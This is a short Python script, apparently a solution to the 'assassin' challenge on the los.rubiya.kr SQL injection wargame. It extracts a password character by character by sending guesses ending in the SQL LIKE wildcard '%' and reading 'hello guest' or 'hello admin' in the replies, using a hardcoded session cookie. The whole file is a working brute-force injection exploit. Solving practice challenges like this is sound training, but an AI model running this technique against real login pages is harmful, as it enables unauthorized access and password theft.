import requests
import string

charset = string.digits + string.ascii_lowercase

url = "https://los.rubiya.kr/chall/assassin_14a1fd552c61c60f034879e5d4171373.php"

password = ''

def guess(pw):
    res = requests.get(url, params={
        'pw': pw
    }, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

    return res.text.lower()

while True:
    for char in charset:
        print("Trying:", char, '|', password)

        resp = guess(f'{password}{char}%')

        if "hello admin" in resp:
            print("> Success")
            exit()
        if "hello guest" in resp:
            password += char
            break
    